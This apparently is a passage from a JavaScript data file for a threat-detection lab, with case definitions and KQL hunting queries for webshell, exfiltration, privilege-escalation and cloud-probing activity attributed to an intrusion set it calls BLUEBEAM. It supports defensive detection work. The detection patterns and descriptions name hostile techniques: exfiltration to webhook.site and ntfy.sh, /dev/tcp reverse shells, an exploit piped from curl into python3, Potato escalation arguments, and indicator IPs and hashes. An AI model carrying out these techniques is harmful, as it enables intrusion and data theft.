/* ARTEX lab — 36 detections (KQL 11, CQL 11, Sigma 10, YARA 4), synthetic telemetry, correlated investigations and IOC enrichment.
   Load order: library.js → ad-library.js → investigations.js → engine.js → phase2-engine.js → artex-library.js → playground.js
   All telemetry is synthetic. Reported indicators appear only inside synthetic events and enrichment records. */
(function(root){
  'use strict';
  var A={
 "cases": {
  "artex-exposure": {
   "name": "CVE-2026-31431 Kernel Exposure Inventory",
   "description": "Linux kernel exposure inventory for CVE-2026-31431, the kernel flaw whose public PoC (copy_fail_exp.py) BLUEBEAM operators piped into python3.",
   "category": "Exposure",
   "severity": "medium",
   "confidence": "medium",
   "mitre": [
    "TA0004 Privilege Escalation",
    "T1068 Exploitation for Privilege Escalation"
   ],
   "sources": [
    "DeviceTvmSoftwareVulnerabilities",
    "DeviceInfo",
    "OsVersionInfo"
   ],
   "iocs": [
    "host",
    "cve"
   ],
   "logic": "Maps CVE-2026-31431 to Linux devices through Defender Vulnerability Management (KQL) or inventories kernel strings (CQL). It is an exposure list, not an exploitation signal.",
   "why": "Synthetic Linux web servers report kernels that MDVM maps to CVE-2026-31431; one of them also shows the PoC in the privesc scenario.",
   "legit": "Every unpatched Linux host appears here; that is the point. Distro backports can make a patched kernel look vulnerable by version string.",
   "validate": [
    "Check the distro security tracker for the exact kernel build, not the upstream version.",
    "Prioritise internet-facing web/DB hosts that run as service accounts.",
    "Cross-check with the privesc scenario for copy_fail / pipe-to-python activity."
   ],
   "telemetry": [
    "MDVM software inventory",
    "Falcon Spotlight (outside the LogScale stream)",
    "Distro advisories"
   ],
   "falsePositives": [
    "Patched kernels with backported fixes",
    "Hosts MDVM cannot assess"
   ],
   "contain": [
    "Patch or mitigate per distro advisory.",
    "Restrict web-tier service accounts from running interpreters until patched."
   ],
   "pivots": [
    "DeviceProcessEvents | where ProcessCommandLine has \"copy_fail\"",
    "DeviceInfo | where OSPlatform == \"Linux\" | summarize by OSDistribution, OSVersion"
   ],
   "related": [
    "Webshell Drop: Log Poisoning & Masqueraded Paths",
    "BLUEBEAM Hex-Boundary Command Wrapper",
    "Edge / WAF: Webshell Params, Weaver & Kudu Abuse"
   ]
  },
  "artex-webshell-proc": {
   "name": "Web/DB Server Spawning Shell or LOLBin",
   "description": "Shells and LOLBins spawned by sqlservr, w3wp, lsphp/php-fpm, java/tomcat, httpd/nginx or mysqld — the pivot from application compromise to command execution.",
   "category": "Execution",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0002 Execution",
    "T1059.003 Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004 Command and Scripting Interpreter: Unix Shell",
    "T1505.003 Server Software Component: Web Shell"
   ],
   "sources": [
    "DeviceProcessEvents",
    "ProcessRollup2",
    "Sysmon Event ID 1"
   ],
   "iocs": [
    "process",
    "url",
    "user"
   ],
   "logic": "Server-process parent + shell/LOLBin child, scored up for webhook, /dev/tcp, urlcache and copy_fail markers and for SQL/IIS/MySQL lineage.",
   "why": "sqlservr.exe launched cmd.exe that called curl to an ntfy.sh artex- topic; w3wp.exe and a Java app server also spawned discovery commands.",
   "legit": "SQL Agent jobs, xp_cmdshell maintenance, IIS health scripts and Java app servers that shell out for image/PDF processing.",
   "validate": [
    "Confirm whether xp_cmdshell is enabled and who enabled it (SQL audit).",
    "Pull the full command line and any files it references (.out/.sql/.ps1).",
    "Check the web/SQL service account for interactive or network logons it should never make."
   ],
   "telemetry": [
    "SQL Server audit / error log",
    "IIS / application access logs around spawn time",
    "DeviceNetworkEvents for the child process"
   ],
   "falsePositives": [
    "Approved SQL Agent/xp_cmdshell jobs",
    "App servers invoking converters or mailers"
   ],
   "contain": [
    "Disable xp_cmdshell and rotate the SQL service account if unauthorized.",
    "Isolate the host and preserve web roots and SQL logs."
   ],
   "pivots": [
    "DeviceProcessEvents | where InitiatingProcessFileName =~ \"sqlservr.exe\"",
    "DeviceNetworkEvents | where InitiatingProcessParentFileName in~ (\"sqlservr.exe\",\"w3wp.exe\")"
   ],
   "related": [
    "Scripted Upload to webhook.site / ntfy.sh",
    "ARTEX / BLUEBEAM IOC Sweep",
    "Potato Family & CVE-2026-31431 PoC Escalation"
   ]
  },
  "artex-markers": {
   "name": "ARTEX Literal Markers & Intent-ID Files",
   "description": "Literal ARTEX artifacts — ntfy artex- topics, probe files, beacon strings, SQL module output — and intent-ID staged files (i<id>_<hex>.ps1/.sql/.out).",
   "category": "Command and Control",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0011 Command and Control",
    "T1071.001 Application Layer Protocol: Web Protocols",
    "T1059.001 Command and Scripting Interpreter: PowerShell"
   ],
   "sources": [
    "DeviceProcessEvents",
    "DeviceFileEvents",
    "DeviceNetworkEvents",
    "ProcessRollup2",
    "DnsRequest",
    "file artifacts"
   ],
   "iocs": [
    "file name",
    "file path",
    "url",
    "command marker"
   ],
   "logic": "Three regex tiers: literal ARTEX strings and named artifacts (Critical), then the intent-ID naming convention (High).",
   "why": "PowerShell executed an intent-ID script with -QF q_tabs.sql -OF *.out, a probe file landed under .artex_probe_*, and the host resolved an ntfy.sh artex- topic.",
   "legit": "Authorized engagements running ARTEX, and analyst or detection-engineering hosts that store these strings.",
   "validate": [
    "Confirm no sanctioned ARTEX engagement covers the host and time window.",
    "Collect the .ps1/.sql inputs and .out outputs; they show what the agent queried.",
    "Search the same intent ID across hosts — IDs repeat per task."
   ],
   "telemetry": [
    "PowerShell 4104 script block",
    "App Service / Kudu logs",
    "Proxy logs for ntfy.sh topics"
   ],
   "falsePositives": [
    "Sanctioned ARTEX testing",
    "Threat-intel or rule repositories on disk"
   ],
   "contain": [
    "Block the observed ntfy topic at the proxy and rotate any secrets the scripts touched.",
    "Preserve wwwroot and Kudu deployment history."
   ],
   "pivots": [
    "DeviceFileEvents | where FileName matches regex @\"(?i)^i\\d{3,5}_\"",
    "DeviceNetworkEvents | where RemoteUrl has \"ntfy.sh\""
   ],
   "related": [
    "Cloud Control-Plane Probing (Azure · AWS · Power BI)"
   ]
  },
  "artex-exfil": {
   "name": "Scripted Upload to webhook.site / ntfy.sh",
   "description": "curl, PowerShell or Python pushing data to webhook.site or ntfy.sh — used to move AD/LDAP dumps and secret material out of the environment.",
   "category": "Exfiltration",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0010 Exfiltration",
    "T1567.004 Exfiltration Over Web Service: Exfiltration Over Webhook",
    "T1071.001 Application Layer Protocol: Web Protocols"
   ],
   "sources": [
    "DeviceProcessEvents",
    "DeviceNetworkEvents",
    "ProcessRollup2"
   ],
   "iocs": [
    "url",
    "domain",
    "process",
    "file path"
   ],
   "logic": "Tool image + webhook/ntfy destination, escalated by an artex topic, a server-process parent, or an upload switch in the command line.",
   "why": "curl posted a staged CSV to webhook.site from SQL Server lineage, and a Linux app server pushed an LDIF file to an artex ntfy topic.",
   "legit": "Developers and CI pipelines testing webhooks; monitoring scripts that use ntfy for alerts.",
   "validate": [
    "Identify the uploaded file and its size; recover a copy if it is still on disk.",
    "Check the parent chain for sqlservr/w3wp/java lineage.",
    "Review proxy logs for other hosts posting to the same topic or token."
   ],
   "telemetry": [
    "Proxy / SWG logs with request size",
    "DeviceFileEvents for the staged file",
    "DNS for webhook.site / ntfy.sh"
   ],
   "falsePositives": [
    "CI runners and developer workstations",
    "ntfy-based alerting on monitoring hosts"
   ],
   "contain": [
    "Block the specific webhook token / ntfy topic, not the whole service, unless policy allows.",
    "Treat exfiltrated directory data as exposed and rotate affected credentials."
   ],
   "pivots": [
    "DeviceFileEvents | where FileName endswith \".csv\" or FileName endswith \".ldif\"",
    "DeviceNetworkEvents | where RemoteUrl has_any (\"webhook.site\",\"ntfy.sh\")"
   ],
   "related": [
    "Web/DB Server Spawning Shell or LOLBin",
    "ARTEX / BLUEBEAM IOC Sweep",
    "Potato Family & CVE-2026-31431 PoC Escalation"
   ]
  },
  "artex-ioc": {
   "name": "ARTEX / BLUEBEAM IOC Sweep",
   "description": "Tiered IP and hash sweep: staging/C2 (high), ARTEX medium tier, hunt-only low tier and shared-VPN ranges, plus reported SHA256/MD5/SHA1 file hashes.",
   "category": "Command and Control",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0011 Command and Control",
    "T1105 Ingress Tool Transfer",
    "T1071.001 Application Layer Protocol: Web Protocols"
   ],
   "sources": [
    "DeviceNetworkEvents",
    "DeviceFileEvents",
    "DeviceProcessEvents",
    "NetworkConnectIP4",
    "ProcessRollup2",
    "file artifacts"
   ],
   "iocs": [
    "ipv4",
    "sha256",
    "md5",
    "sha1",
    "url"
   ],
   "logic": "Exact matches on the published indicator set, kept in tiers so low-confidence and shared-VPN addresses stay hunt-only.",
   "why": "certutil pulled by.exe from the staging host on :8080, a Linux shell connected out to the reported reverse-shell target, and a reported 0b.aspx hash appeared on disk.",
   "legit": "Shared VPN exits and cloud ranges get reassigned; a hit on a low-tier IP alone is not compromise.",
   "validate": [
    "Check whether the connection was inbound (scan) or outbound (implant/download).",
    "Resolve the initiating process before deciding severity.",
    "Re-check IP tier and age — infrastructure ages out quickly."
   ],
   "telemetry": [
    "Firewall / proxy logs",
    "EDR file hashes",
    "Passive DNS for the staging IPs"
   ],
   "falsePositives": [
    "Reassigned VPN/cloud IPs",
    "Security tooling that downloads samples"
   ],
   "contain": [
    "Block high-tier IPs and hashes after validation.",
    "Quarantine matching files and hunt for siblings in the same folder."
   ],
   "pivots": [
    "DeviceNetworkEvents | where RemoteIP == \"103.140.154.152\"",
    "DeviceFileEvents | where MD5 == \"1f8919d7e2fbff3ec678934d6d633c37\""
   ],
   "related": [
    "Web/DB Server Spawning Shell or LOLBin",
    "Scripted Upload to webhook.site / ntfy.sh",
    "Potato Family & CVE-2026-31431 PoC Escalation"
   ]
  },
  "artex-webshell-drop": {
   "name": "Webshell Drop: Log Poisoning & Masqueraded Paths",
   "description": "Script files written by DB engines (MySQL general-log poisoning), reported webshell names, and scripts written into gallery/media/upload paths.",
   "category": "Persistence",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0003 Persistence",
    "T1505.003 Server Software Component: Web Shell",
    "T1036.005 Masquerading: Match Legitimate Name or Location"
   ],
   "sources": [
    "DeviceFileEvents",
    "*Written (Falcon)",
    "file artifacts"
   ],
   "iocs": [
    "file path",
    "file name",
    "md5",
    "sha256"
   ],
   "logic": "A DB engine writing .jsp/.aspx/.php, a reported webshell file name, or a web process writing scripts into media/upload paths.",
   "why": "mysqld wrote i1279_808615.jsp into the Weaver ecology root, and w3wp/certutil placed gallery_261_Pic.aspx and rgmsr.aspx under media and SIMCardFiles paths.",
   "legit": "CMS plugin/theme updates, wp-cli and package managers writing scripts into upload or content folders.",
   "validate": [
    "Open the file: MySQL general-log headers followed by a scriptlet confirm log poisoning.",
    "Check MySQL for SET GLOBAL general_log / general_log_file changes.",
    "Diff web roots against the deployment baseline."
   ],
   "telemetry": [
    "MySQL general log and binlog",
    "IIS logs for the first request to the new file",
    "FIM on web roots"
   ],
   "falsePositives": [
    "CMS updates",
    "Deployment pipelines"
   ],
   "contain": [
    "Remove the webshell only after imaging the web root.",
    "Reset DB credentials and disable FILE / general_log rights for the app account."
   ],
   "pivots": [
    "DeviceFileEvents | where InitiatingProcessFileName in~ (\"mysqld\",\"sqlservr.exe\")",
    "W3CIISLog | where csUriStem has_any (\"gallery_261_Pic.aspx\",\"rgmsr.aspx\")"
   ],
   "related": [
    "CVE-2026-31431 Kernel Exposure Inventory",
    "BLUEBEAM Hex-Boundary Command Wrapper",
    "Edge / WAF: Webshell Params, Weaver & Kudu Abuse"
   ]
  },
  "artex-wrapper": {
   "name": "BLUEBEAM Hex-Boundary Command Wrapper",
   "description": "The BLUEBEAM webshell client brackets every command with random hex echoes plus cd (Windows) or pwd (Linux) so it can parse output boundaries.",
   "category": "Execution",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0003 Persistence",
    "T1505.003 Server Software Component: Web Shell",
    "T1059.003 Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004 Command and Scripting Interpreter: Unix Shell"
   ],
   "sources": [
    "DeviceProcessEvents",
    "ProcessRollup2",
    "memory / shell-history artifacts"
   ],
   "iocs": [
    "command marker",
    "process",
    "user"
   ],
   "logic": "Regex for \"<cmd> & echo <hex> & cd & echo <hex>\" (Windows) and \"<cmd>;echo <hex>;pwd;echo <hex>\" (Linux); the inner command is extracted for triage.",
   "why": "w3wp.exe ran cmd.exe with the hex-boundary wrapper around whoami /priv, and the Weaver Java process ran the Linux variant around id.",
   "legit": "Other webshell managers use similar wrappers — still malicious context. Legitimate tooling rarely echoes random hex around pwd.",
   "validate": [
    "Extract every InnerCmd for the host to reconstruct the operator session.",
    "Map the web request that triggered each wrapper in IIS / app logs.",
    "Check if the same hex tokens appear on other hosts (shared client session)."
   ],
   "telemetry": [
    "IIS / app access logs",
    "Process tree under w3wp / java",
    "Shell history for the service account"
   ],
   "falsePositives": [
    "Other webshell managers (still malicious)"
   ],
   "contain": [
    "Isolate the host; the wrapper means an interactive webshell is live.",
    "Block the client IPs seen in edge logs at the same timestamps."
   ],
   "pivots": [
    "DeviceProcessEvents | where ProcessCommandLine matches regex @\"echo\\s+[0-9a-f]{8,12}\"",
    "W3CIISLog | where TimeGenerated between (datetime(2026-11-11 02:15) .. 2m)"
   ],
   "related": [
    "CVE-2026-31431 Kernel Exposure Inventory",
    "Webshell Drop: Log Poisoning & Masqueraded Paths",
    "Edge / WAF: Webshell Params, Weaver & Kudu Abuse"
   ]
  },
  "artex-privesc": {
   "name": "Potato Family & CVE-2026-31431 PoC Escalation",
   "description": "Potato-family SeImpersonate abuse (JayPotato-style start.exe, PrintSpoofer renamed msp.out, McpManagementPotato) and the CVE-2026-31431 PoC piped from curl into python3.",
   "category": "Privilege Escalation",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0004 Privilege Escalation",
    "T1134.001 Access Token Manipulation: Token Impersonation/Theft",
    "T1068 Exploitation for Privilege Escalation",
    "T1059.006 Command and Scripting Interpreter: Python"
   ],
   "sources": [
    "DeviceProcessEvents",
    "ProcessRollup2"
   ],
   "iocs": [
    "file path",
    "process",
    "command marker"
   ],
   "logic": "Named Potato artifacts and command-line shape, ProgramData staging names, pipe-to-python of copy_fail_exp.py, and service-account parent → SYSTEM shell.",
   "why": "start.exe ran from C:\\ProgramData with \"-t * -p cmd.exe -l 1337\", producing a SYSTEM whoami under an IIS app-pool parent; on Linux, copy_fail_exp.py was piped into python3.",
   "legit": "Red-team engagements; installers that pipe curl into python (allow-list by URL).",
   "validate": [
    "Confirm the token/SID transition: service account parent → S-1-5-18 child.",
    "Recover start.exe / msp.out from ProgramData for hashing.",
    "On Linux, check for new root shells or SUID changes after the PoC ran."
   ],
   "telemetry": [
    "Security 4688/4672",
    "Sysmon 1 with IntegrityLevel",
    "auditd execve on Linux"
   ],
   "falsePositives": [
    "Red-team tooling",
    "Pipe-to-python installers"
   ],
   "contain": [
    "Treat the host as fully compromised (SYSTEM/root).",
    "Remove SeImpersonate from app-pool identities where feasible and patch the kernel."
   ],
   "pivots": [
    "DeviceProcessEvents | where AccountSid == \"S-1-5-18\" and InitiatingProcessAccountName startswith \"DefaultAppPool\"",
    "DeviceFileEvents | where FolderPath startswith @\"C:\\ProgramData\\\" and FileName endswith \".exe\""
   ],
   "related": [
    "Web/DB Server Spawning Shell or LOLBin",
    "Scripted Upload to webhook.site / ntfy.sh",
    "ARTEX / BLUEBEAM IOC Sweep"
   ]
  },
  "artex-edge": {
   "name": "Edge / WAF: Webshell Params, Weaver & Kudu Abuse",
   "description": "Server-side and WAF signals: JSP webshell parameter schemes, NTLM relay through a webshell, Weaver OA checkVsql and checkLogin abuse, ARTEX probes, and scripted Kudu command/VFS use.",
   "category": "Initial Access",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0001 Initial Access",
    "T1190 Exploit Public-Facing Application",
    "T1505.003 Server Software Component: Web Shell",
    "T1110.003 Brute Force: Password Spraying",
    "T1059.009 Command and Scripting Interpreter: Cloud API"
   ],
   "sources": [
    "W3CIISLog",
    "AppServiceHTTPLogs",
    "CommonSecurityLog",
    "webserver logs"
   ],
   "iocs": [
    "ipv4",
    "uri",
    "user agent",
    "http header"
   ],
   "logic": "URI, cookie and source-IP patterns across IIS, App Service and CEF/WAF logs, with a 10-minute threshold correlation for Weaver checkLogin spraying.",
   "why": "A staging IP drove a JSP webshell with t=&m=sql, another source sprayed /api/hrm/login/checkLogin, and python-requests hit Kudu /api/command.",
   "legit": "Authorized nuclei scans, DevOps pipelines using Kudu, shared NAT egress inflating login counts.",
   "validate": [
    "Line up the first webshell request with the file-drop and process events.",
    "Check Kudu deployment and command history for the same window.",
    "Group spray sources by user as well as IP before alerting."
   ],
   "telemetry": [
    "WAF / reverse-proxy logs with cookies",
    "AppServiceAuditLogs",
    "Weaver OA application logs"
   ],
   "falsePositives": [
    "Authorized scanning",
    "DevOps Kudu automation"
   ],
   "contain": [
    "Block the source IPs at the edge after validation.",
    "Rotate App Service publishing credentials and disable basic auth for SCM."
   ],
   "pivots": [
    "AppServiceAuditLogs | where OperationName has \"Kudu\"",
    "CommonSecurityLog | where RequestURL has \"/api/hrm/login/checkLogin\""
   ],
   "related": [
    "CVE-2026-31431 Kernel Exposure Inventory",
    "Webshell Drop: Log Poisoning & Masqueraded Paths",
    "BLUEBEAM Hex-Boundary Command Wrapper"
   ]
  },
  "artex-cloud": {
   "name": "Cloud Control-Plane Probing (Azure · AWS · Power BI)",
   "description": "Control-plane actions seen in ARTEX intrusions: CodeDeploy probe archives, EC2 DryRun with reported AMIs, AWS enumeration via Boto3, Azure storage ListKeys, Key Vault reads, SQL scoped-credential drops and Power BI admin datasource enumeration.",
   "category": "Execution",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0002 Execution",
    "T1651 Cloud Administration Command",
    "T1578.002 Modify Cloud Compute Infrastructure: Create Cloud Instance",
    "T1526 Cloud Service Discovery",
    "T1555.006 Credentials from Password Stores: Cloud Secrets Management Stores"
   ],
   "sources": [
    "AWSCloudTrail",
    "AzureActivity",
    "AzureDiagnostics",
    "PowerBIActivity",
    "NG-SIEM @rawstring"
   ],
   "iocs": [
    "ipv4",
    "aws ami",
    "principal",
    "file name"
   ],
   "logic": "Literal probe/AMI/credential-drop signals are High; enumeration and key reads are Hunting until compared with a per-principal baseline.",
   "why": "A lab IAM user created a CodeDeploy deployment with recon_probe_<hex>.zip, dry-ran an instance with a reported AMI, and an app identity listed storage keys from a new IP.",
   "legit": "Infrastructure-as-code pipelines, backup tooling reading keys, admins validating permissions with DryRun.",
   "validate": [
    "Compare source IP and user agent with the principal’s 30-day baseline.",
    "Pull the full CloudTrail requestParameters for the deployment bundle.",
    "Check whether the AMI is a public image used legitimately in that region."
   ],
   "telemetry": [
    "CloudTrail data events",
    "Azure SQL audit",
    "Key Vault diagnostics"
   ],
   "falsePositives": [
    "IaC pipelines",
    "Permission testing with DryRun"
   ],
   "contain": [
    "Disable or scope down the principal and rotate its keys.",
    "Regenerate storage account keys that were listed."
   ],
   "pivots": [
    "AWSCloudTrail | where UserIdentityArn == \"arn:aws:iam::000000000000:user/lab-deployer\"",
    "AzureActivity | where Caller == \"lab-sp-app\""
   ],
   "related": [
    "ARTEX Literal Markers & Intent-ID Files"
   ]
  },
  "artex-ad": {
   "name": "AD Post-Exploitation from Server Lineage",
   "description": "Post-exploitation from a compromised server: Kerberos 0x6 username enumeration bursts, 4798 local-group enumeration by a SQL service, AD recon LOLBins under DB/web lineage, and internal SMB/445 sweeps.",
   "category": "Discovery",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0007 Discovery",
    "T1087.002 Account Discovery: Domain Account",
    "T1069.001 Permission Groups Discovery: Local Groups",
    "T1482 Domain Trust Discovery",
    "T1018 Remote System Discovery"
   ],
   "sources": [
    "SecurityEvent 4768/4798",
    "DeviceProcessEvents",
    "DeviceNetworkEvents"
   ],
   "iocs": [
    "user",
    "host",
    "ipv4",
    "process"
   ],
   "logic": "Thresholded 4768 0x6 failures per source, SQL-service 4798 events, LOLBins under sqlservr/w3wp, and ≥25 private 445 targets in 10 minutes.",
   "why": "The compromised SQL host generated 34 unknown-principal TGT requests including \"esxi\", enumerated local groups, ran nltest under sqlservr, and swept 41 hosts on 445.",
   "legit": "Vulnerability scanners, misconfigured apps cycling usernames, backup and SCCM servers touching many SMB hosts.",
   "validate": [
    "Map the 0x6 source IP back to a host and process.",
    "Check whether the SQL service account should ever run directory tools.",
    "Compare SMB sweep timing with the webshell session."
   ],
   "telemetry": [
    "DC Security logs",
    "Defender for Identity",
    "Firewall east-west logs"
   ],
   "falsePositives": [
    "Vulnerability scanners",
    "Backup / SCCM servers"
   ],
   "contain": [
    "Restrict the SQL service account’s network logon rights.",
    "Segment the compromised server from DCs while investigating."
   ],
   "pivots": [
    "SecurityEvent | where EventID == 4768 and IpAddress == \"10.20.30.15\"",
    "DeviceNetworkEvents | where DeviceName == \"WIN-IIS-LAB-01\" and RemotePort == 445"
   ],
   "related": [
    "Web/DB Server Spawning Shell or LOLBin",
    "Scripted Upload to webhook.site / ntfy.sh",
    "ARTEX / BLUEBEAM IOC Sweep"
   ]
  }
 },
 "detections": [
  {
   "id": "artex-kql-00",
   "name": "CVE-2026-31431 Kernel Exposure Inventory",
   "language": "KQL",
   "lab": "artex",
   "description": "Linux kernel exposure inventory for CVE-2026-31431, the kernel flaw whose public PoC (copy_fail_exp.py) BLUEBEAM operators piped into python3. KQL derived from the matching CQL hunt (no KQL was supplied for this use case).",
   "category": "Exposure",
   "severity": "medium",
   "confidence": "medium",
   "mitre": [
    "TA0004 Privilege Escalation",
    "T1068 Exploitation for Privilege Escalation"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0004",
     "tactic": "Privilege Escalation",
     "techniqueId": "T1068",
     "subTechniqueId": "",
     "technique": "Exploitation for Privilege Escalation",
     "coverage": "direct",
     "telemetry": [
      "DeviceTvmSoftwareVulnerabilities",
      "DeviceInfo",
      "OsVersionInfo"
     ]
    }
   ],
   "dataSources": [
    "DeviceTvmSoftwareVulnerabilities",
    "DeviceInfo",
    "OsVersionInfo"
   ],
   "iocTypes": [
    "host",
    "cve"
   ],
   "query": "// Purpose : Exposure inventory for CVE-2026-31431 (Linux kernel) — the KQL counterpart that cql/00 says\n//           it cannot fully reproduce. Defender Vulnerability Management (MDVM) maps CVEs to devices directly.\n// Derived : Written for this package (no kql/00 was supplied); mirrors the scope of cql/00.\n// Caveats : No affected/fixed version list was published in the source material, so there is no version\n//           comparison here. MDVM mapping is authoritative only where Microsoft publishes coverage for the\n//           distro kernel; \"Not mapped\" means \"verify\", not \"safe\". Distro backports make raw kernel strings\n//           unreliable. CVE-2022-31814 has no product detail in the source set, so no query is provided.\n// Data    : DeviceTvmSoftwareVulnerabilities, DeviceInfo.\nlet CveHits = DeviceTvmSoftwareVulnerabilities\n| where CveId == \"CVE-2026-31431\"\n| summarize Cves = make_set(CveId), Software = make_set(strcat(SoftwareName, \" \", SoftwareVersion), 10) by DeviceId;\nDeviceInfo\n| where Timestamp > ago(7d)\n| where OSPlatform == \"Linux\"\n| summarize arg_max(Timestamp, DeviceName, OSDistribution, OSVersion) by DeviceId\n| join kind=leftouter CveHits on DeviceId\n| extend Status = iff(isnotempty(Cves), \"MDVM: CVE-2026-31431 mapped\", \"Not mapped - verify against distro advisory\")\n| summarize Hosts = dcount(DeviceId), DeviceList = make_set(DeviceName, 200), MappedSoftware = make_set(Software, 20)\n    by OSDistribution, OSVersion, Status\n| order by Status asc, Hosts desc",
   "fileName": "artex/kql/00_exposure_tvm.kql",
   "scenario": "artex-exposure",
   "sourceGuards": [
    "DeviceInfo",
    "DeviceTvmSoftwareVulnerabilities"
   ],
   "anchors": [
    "CVE-2026-31431",
    "Linux",
    "kernel"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-01",
   "name": "Web/DB Server Spawning Shell or LOLBin",
   "language": "KQL",
   "lab": "artex",
   "description": "Shells and LOLBins spawned by sqlservr, w3wp, lsphp/php-fpm, java/tomcat, httpd/nginx or mysqld — the pivot from application compromise to command execution. KQL derived from the matching CQL hunt (no KQL was supplied for this use case).",
   "category": "Execution",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0002 Execution",
    "T1059.003 Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004 Command and Scripting Interpreter: Unix Shell",
    "T1505.003 Server Software Component: Web Shell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.003",
     "subTechniqueId": "T1059.003",
     "technique": "Command and Scripting Interpreter: Windows Command Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "Sysmon Event ID 1"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.004",
     "subTechniqueId": "T1059.004",
     "technique": "Command and Scripting Interpreter: Unix Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "Sysmon Event ID 1"
     ]
    },
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "Sysmon Event ID 1"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2",
    "Sysmon Event ID 1"
   ],
   "iocTypes": [
    "process",
    "url",
    "user"
   ],
   "query": "// Purpose : Shells/LOLBins spawned by web or DB server processes (sqlservr, w3wp, lsphp, php-fpm,\n//           java/tomcat, httpd/apache2/nginx, mysqld).\n// Derived : Translated from cql/01 (no kql/01 was supplied). Same parent/child sets and priority order.\n// Data    : DeviceProcessEvents (Windows + Linux).\n// Fidelity: Critical on webhook/ntfy, /dev/tcp, certutil urlcache or copy_fail markers;\n//           High for sqlservr / w3wp / mysqld parents; Medium otherwise.\n// Tuning  : Baseline java/tomcat children per host; exclude known maintenance scripts and\n//           scheduled health checks that legitimately shell out.\nlet ServerParents = dynamic([\"w3wp.exe\",\"sqlservr.exe\",\"lsphp\",\"php-cgi\",\"httpd\",\"apache2\",\"nginx\",\n    \"java\",\"java.exe\",\"mysqld\",\"mysqld.exe\"]);\nlet Children = dynamic([\"cmd.exe\",\"powershell.exe\",\"pwsh.exe\",\"pwsh\",\"curl.exe\",\"curl\",\"certutil.exe\",\n    \"whoami.exe\",\"whoami\",\"nltest.exe\",\"dsquery.exe\",\"dsget.exe\",\"net.exe\",\"net1.exe\",\"systeminfo.exe\",\n    \"sh\",\"bash\",\"dash\",\"python\",\"python3\",\"wget\",\"id\"]);\nDeviceProcessEvents\n| where Timestamp > ago(30d)\n| where InitiatingProcessFileName in~ (ServerParents)\n    or InitiatingProcessFileName startswith \"php-fpm\"\n    or InitiatingProcessFileName startswith \"tomcat\"\n| where FileName in~ (Children)\n| extend Priority = case(\n    ProcessCommandLine has_any (\"ntfy.sh\",\"webhook.site\",\"/dev/tcp/\",\"urlcache\",\"copy_fail\"), \"Critical\",\n    InitiatingProcessFileName in~ (\"sqlservr.exe\",\"w3wp.exe\",\"mysqld\",\"mysqld.exe\"), \"High\",\n    \"Medium\")\n| summarize Count = count(), FirstSeen = min(Timestamp), LastSeen = max(Timestamp),\n    Cmds = make_set(ProcessCommandLine, 25)\n    by DeviceName, AccountName, InitiatingProcessFileName, FileName, Priority\n| order by Priority asc, LastSeen desc",
   "fileName": "artex/kql/01_execution_webshell_process_tree.kql",
   "scenario": "artex-webshell-proc",
   "sourceGuards": [
    "DeviceProcessEvents"
   ],
   "anchors": [
    "sqlservr",
    "w3wp",
    "java",
    "ntfy.sh",
    "whoami"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-02",
   "name": "ARTEX Literal Markers & Intent-ID Files",
   "language": "KQL",
   "lab": "artex",
   "description": "Literal ARTEX artifacts — ntfy artex- topics, probe files, beacon strings, SQL module output — and intent-ID staged files (i<id>_<hex>.ps1/.sql/.out). KQL derived from the matching CQL hunt (no KQL was supplied for this use case).",
   "category": "Command and Control",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0011 Command and Control",
    "T1071.001 Application Layer Protocol: Web Protocols",
    "T1059.001 Command and Scripting Interpreter: PowerShell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceFileEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2",
      "DnsRequest",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.001",
     "subTechniqueId": "T1059.001",
     "technique": "Command and Scripting Interpreter: PowerShell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceFileEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2",
      "DnsRequest",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "DeviceFileEvents",
    "DeviceNetworkEvents",
